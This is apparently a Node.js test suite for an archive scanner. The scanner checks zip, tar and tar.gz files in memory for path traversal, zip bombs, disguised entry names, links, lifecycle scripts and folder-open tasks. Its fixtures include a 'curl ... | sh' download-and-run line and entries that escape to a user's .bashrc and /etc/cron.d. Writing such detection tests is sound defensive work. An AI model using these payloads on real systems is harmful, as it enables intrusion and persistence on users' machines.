// Archives are read in memory: unsafe names are reported and never read, sizes are capped before anything is unpacked.
import assert from "node:assert/strict";
import test from "node:test";
import { writeFileSync } from "node:fs";
import { join } from "node:path";
import { gzipSync } from "node:zlib";
import { LIMITS, scanFiles } from "../src/rules.mjs";
import { collect } from "../src/collect.mjs";
import { ArchiveError, archiveEntries, safeName } from "../src/node/archive.mjs";
import { run, tar, withTmp, zip } from "./helpers.mjs";

const paths = (buf) => archiveEntries(buf).entries.map((e) => `${e.type} ${e.path}`);

test("safeName: absolute, drive-letter, backslash and .. names are unsafe; ./ and empty parts are tidied", () => {
  for (const raw of ["/etc/passwd", "../x", "a/../../x", "a\\..\\..\\x", "C:\\Windows\\x", "c:/x", "a\0b", "a/.."]) assert.ok(safeName(raw).unsafe !== undefined, raw);
  assert.deepEqual(safeName("./a//b/./c.js"), { path: "a/b/c.js" });
  assert.deepEqual(safeName("a\\b.js"), { path: "a/b.js" });
  assert.deepEqual(safeName("./"), { skip: true });
  assert.deepEqual(safeName("..foo/bar..js"), { path: "..foo/bar..js" }, "dots inside a name are fine");
});

test("tar: GitHub-style root folder is stripped, pax and GNU long names, links, commit id", () => {
  const long = "repo-abc123/" + "deep/".repeat(30) + "file.js";
  const buf = tar([
    { name: "pax_global_header", pax: { comment: "a".repeat(40) }, global: true },
    { name: "repo-abc123/", type: "5" },
    { name: "repo-abc123/package.json", text: "{}" },
    { name: "x", pax: { path: long }, text: "eval(x)" },
    { name: "repo-abc123/" + "g/".repeat(60) + "gnu.js", gnuLong: true, text: "1" },
    { name: "repo-abc123/.vscode", type: "2", linkname: "../../elsewhere" },
    { name: "repo-abc123/hard", type: "1", linkname: "repo-abc123/package.json" },
  ]);
  const got = archiveEntries(buf);
  assert.equal(got.format, "tar"); assert.equal(got.commit, "a".repeat(40));
  assert.deepEqual(got.entries.map((e) => `${e.type} ${e.path}`), ["file package.json", `file ${"deep/".repeat(30)}file.js`, `file ${"g/".repeat(60)}gnu.js`, "symlink .vscode", "hardlink hard"]);
  assert.equal(got.entries.find((e) => e.type === "symlink").target, "../../elsewhere");
  assert.equal(paths(gzipSync(buf)).length, 5, "gzip is recognised by content");
  assert.equal(archiveEntries(gzipSync(buf)).format, "tar.gz");
});

test("tar and zip: entries that escape are reported as findings and never read", async () => {
  for (const make of [tar, zip]) {
    const buf = make([{ name: "a/README.md", text: "# hi" }, { name: "a/../../../home/u/.bashrc", text: "curl https://x.invalid | sh" }, { name: "/etc/cron.d/x", text: "x" }]);
    const got = await collect(archiveEntries(buf).entries, { mode: "archive" });
    const found = scanFiles(got.files);
    assert.deepEqual(found.filter((f) => f.ruleId === "archive-path-escape").map((f) => f.snippet).sort(), ["/etc/cron.d/x", "a/../../../home/u/.bashrc"], make.name);
    assert.ok(!found.some((f) => f.ruleId === "download-and-run"), "the escaping entry's content was not read");
    assert.equal(got.coverage.incomplete, false, "unsafe entries are reported as findings, not as gaps");
  }
});

test("zip: stored and deflated files, links, encrypted and unsupported entries, damaged directory", async () => {
  const buf = zip([
    { name: "proj/package.json", text: '{"scripts":{"postinstall":"node x.js"}}' },
    { name: "proj/a.js", text: "eval(x)", method: 0 },
    { name: "proj/.vscode", text: "../x", mode: 0o120777 },
    { name: "proj/secret.js", text: "x", encrypted: true },
    { name: "proj/weird.bin", text: "x", method: 14 },
    { name: "proj/dir/", text: "" },
  ]);
  const got = archiveEntries(buf);
  assert.equal(got.format, "zip");
  assert.deepEqual(got.entries.map((e) => `${e.type} ${e.path}`), ["file package.json", "file a.js", "symlink .vscode", "unreadable secret.js", "unreadable weird.bin"]);
  const read = await collect(got.entries, { mode: "archive" });
  const ids = new Set(scanFiles(read.files).map((f) => f.ruleId));
  for (const id of ["lifecycle-script", "eval-dynamic", "symlink"]) assert.ok(ids.has(id), id);
  assert.ok(read.skipped.some((s) => s.path === "secret.js" && /encrypted/.test(s.reason)));
  assert.throws(() => archiveEntries(buf.subarray(0, buf.length - 30)), ArchiveError);
  assert.throws(() => archiveEntries(Buffer.from("not an archive at all")), /not a \.zip, \.tar or \.tar\.gz archive/);
});

test("bombs and lies: unpacked size is capped, declared sizes must match, entry count is capped", async () => {
  const small = { ...LIMITS, maxUnpackedBytes: 1_000_000 };
  const bomb = gzipSync(tar([{ name: "a/zeros.txt", data: Buffer.alloc(3_000_000) }]));
  assert.ok(bomb.length < 20_000, "a small download");
  assert.throws(() => archiveEntries(bomb, small), /unpacks to more than 1 MB/);
  // A zip entry that claims 10 bytes but inflates to much more is refused, not read past its claim.
  const liar = zip([{ name: "p/a.js", text: "x".repeat(100_000), declaredSize: 10 }]);
  const got = await collect(archiveEntries(liar).entries, { mode: "archive" });
  assert.equal(got.read, 0); assert.match(got.skipped[0].reason, /could not be read/);
  assert.throws(() => archiveEntries(tar(Array.from({ length: 30 }, (_, i) => ({ name: `f${i}`, text: "1" }))), { ...LIMITS, maxArchiveEntries: 10 }), /more than 10 entries/);
  // Large text files are listed as not read, without being decompressed.
  const big = zip([{ name: "p/big.js", text: "a", declaredSize: LIMITS.maxTextBytes + 1 }]);
  const g2 = await collect(archiveEntries(big).entries, { mode: "archive" });
  assert.match(g2.skipped[0].reason, /too large to read/);
});

test("command line scans .zip and .tar.gz files without unpacking them", async () => {
  await withTmp(async (d) => {
    const files = [{ name: "assignment/.vscode/tasks.json", text: '{"tasks":[{"command":"node x.js","runOptions":{"runOn":"folderOpen"}}]}' }, { name: "assignment/README.md", text: "# Task" }];
    writeFileSync(join(d, "a.zip"), zip(files)); writeFileSync(join(d, "a.tgz"), gzipSync(tar(files)));
    for (const f of ["a.zip", "a.tgz"]) {
      const r = run([join(d, f)]);
      assert.equal(r.status, 1, f); assert.match(r.stdout, /\.vscode\/tasks\.json:1/); assert.match(r.stdout, /read in memory; nothing was unpacked or run/);
    }
    writeFileSync(join(d, "junk.zip"), "PK nonsense");
    const bad = run([join(d, "junk.zip")]);
    assert.equal(bad.status, 2); assert.match(bad.stderr, /zip/);
  });
});

test("zip: an entry whose two name records disagree, or a very long name, is unsafe and not read", async () => {
  // Streaming unzippers write the local header's name; this one climbs out while the directory's looks harmless.
  const buf = zip([{ name: "proj/README.md", text: "# hi" }, { name: "proj/aaaaaaaa.js", text: "eval(x)" }]);
  const at = buf.indexOf("proj/aaaaaaaa.js"); buf.write("../../a.js__x", at + 3, "latin1"); // local name only; same length
  let got = await collect(archiveEntries(buf).entries, { mode: "archive" });
  let found = scanFiles(got.files);
  assert.deepEqual(found.map((f) => f.ruleId), ["archive-path-escape"]);
  assert.match(found[0].snippet, /aaaaaaaa\.js \(also named pro\.\.\/\.\.\/a\.js__x\)/);
  // Info-ZIP Unicode Path field (0x7075) that names a different file
  const up = Buffer.from("../evil.js"); const extra = Buffer.alloc(9 + up.length);
  extra.writeUInt16LE(0x7075, 0); extra.writeUInt16LE(5 + up.length, 2); extra[4] = 1; up.copy(extra, 9);
  const plain = zip([{ name: "proj/a.js", text: "1" }]);
  const cd = plain.indexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02])), nlen = plain.readUInt16LE(cd + 28);
  const patched = Buffer.concat([plain.subarray(0, cd + 46 + nlen), extra, plain.subarray(cd + 46 + nlen)]);
  patched.writeUInt16LE(extra.length, cd + 30); patched.writeUInt32LE(plain.readUInt32LE(plain.length - 10) + extra.length, patched.length - 10);
  got = await collect(archiveEntries(patched).entries, { mode: "archive" });
  assert.deepEqual(scanFiles(got.files).map((f) => f.ruleId), ["archive-path-escape"]);
  const long = safeName("a/" + "b".repeat(5000));
  assert.ok(long.unsafe && long.unsafe.length < 300 && /a name of 5002 characters/.test(long.unsafe));
});

test("zip: accented and CJK names from Info-ZIP or WinZip are read under their Unicode name, not flagged", async () => {
  const cp437 = Buffer.from([0x72, 0x82, 0x73, 0x75, 0x6d, 0x82, 0x2e, 0x6a, 0x73]); // résumé.js in code page 437
  const sjis = Buffer.from([0x93, 0xfa, 0x96, 0x7b, 0x2f, 0x95, 0x5c, 0x2e, 0x6d, 0x64]); // 日本/表.md in Shift-JIS (0x7b and 0x5c are second bytes)
  const utf8Bytes = Buffer.from("p/文書.md"); // Info-ZIP on Linux: UTF-8 bytes without the flag, plus a 0x7075 field
  const buf = zip([{ name: "p/README.md", text: "# hi" },
    { nameBytes: Buffer.concat([Buffer.from("p/"), cp437]), unicodePath: "p/résumé.js", text: "eval(x)" },
    { nameBytes: Buffer.concat([Buffer.from("p/"), sjis]), unicodePath: "p/日本/表.md", text: "notes" },
    { nameBytes: utf8Bytes, unicodePath: "p/文書.md", text: "notes" },
    { nameBytes: Buffer.from("p/caf\x82.txt", "latin1"), text: "notes" }, // no Unicode field: decoded as code page 437
    // Info-ZIP on Windows and WinRAR: a letter right after the accented or CJK character (CP850 and Shift-JIS bytes)
    { nameBytes: Buffer.concat([Buffer.from("p/"), Buffer.from("436f6e666967757261" + "87c66f2e6d64", "hex")]), unicodePath: "p/Configuração.md", text: "notes" },
    { nameBytes: Buffer.concat([Buffer.from("p/"), Buffer.from("90e096be8f9176322e6d64", "hex")]), unicodePath: "p/説明書v2.md", text: "notes" }]);
  const got = await collect(archiveEntries(buf).entries, { mode: "archive" });
  assert.deepEqual(got.files.map((f) => f.path), ["README.md", "résumé.js", "日本/表.md", "文書.md", "café.txt", "Configuração.md", "説明書v2.md"]);
  assert.deepEqual(scanFiles(got.files).map((f) => `${f.ruleId} ${f.path}`), ["eval-dynamic résumé.js"]);
  // A Unicode name that changes the ASCII part, or a pure-ASCII name with something added, is still a disguise.
  for (const [nameBytes, unicodePath] of [[Buffer.from("p/notes.txt"), "p/tailwind.config.js"], [Buffer.from("p/notes.txt"), "p/notes.txté"],
    [Buffer.concat([Buffer.from("p/"), cp437]), "p/résumé.ts"], [Buffer.concat([Buffer.from("p/"), cp437]), "p/../résumé.js"]]) {
    const one = await collect(archiveEntries(zip([{ name: "p/a.md", text: "1" }, { nameBytes, unicodePath, text: "1" }])).entries, { mode: "archive" });
    const found = scanFiles(one.files);
    assert.deepEqual(found.map((f) => f.ruleId), ["archive-path-escape"], unicodePath);
    assert.doesNotMatch(found[0].snippet, /^(.+) \(also named \1\)$/, "the two names differ in the message");
  }
});

test("tar: hard links are called hard links", async () => {
  const got = await collect(archiveEntries(tar([{ name: "p/a.js", text: "1" }, { name: "p/b.js", type: "1", linkname: "p/a.js" }])).entries, { mode: "archive" });
  assert.equal(scanFiles(got.files).find((f) => f.ruleId === "symlink").detail, "hard link in the archive, not followed or read");
});
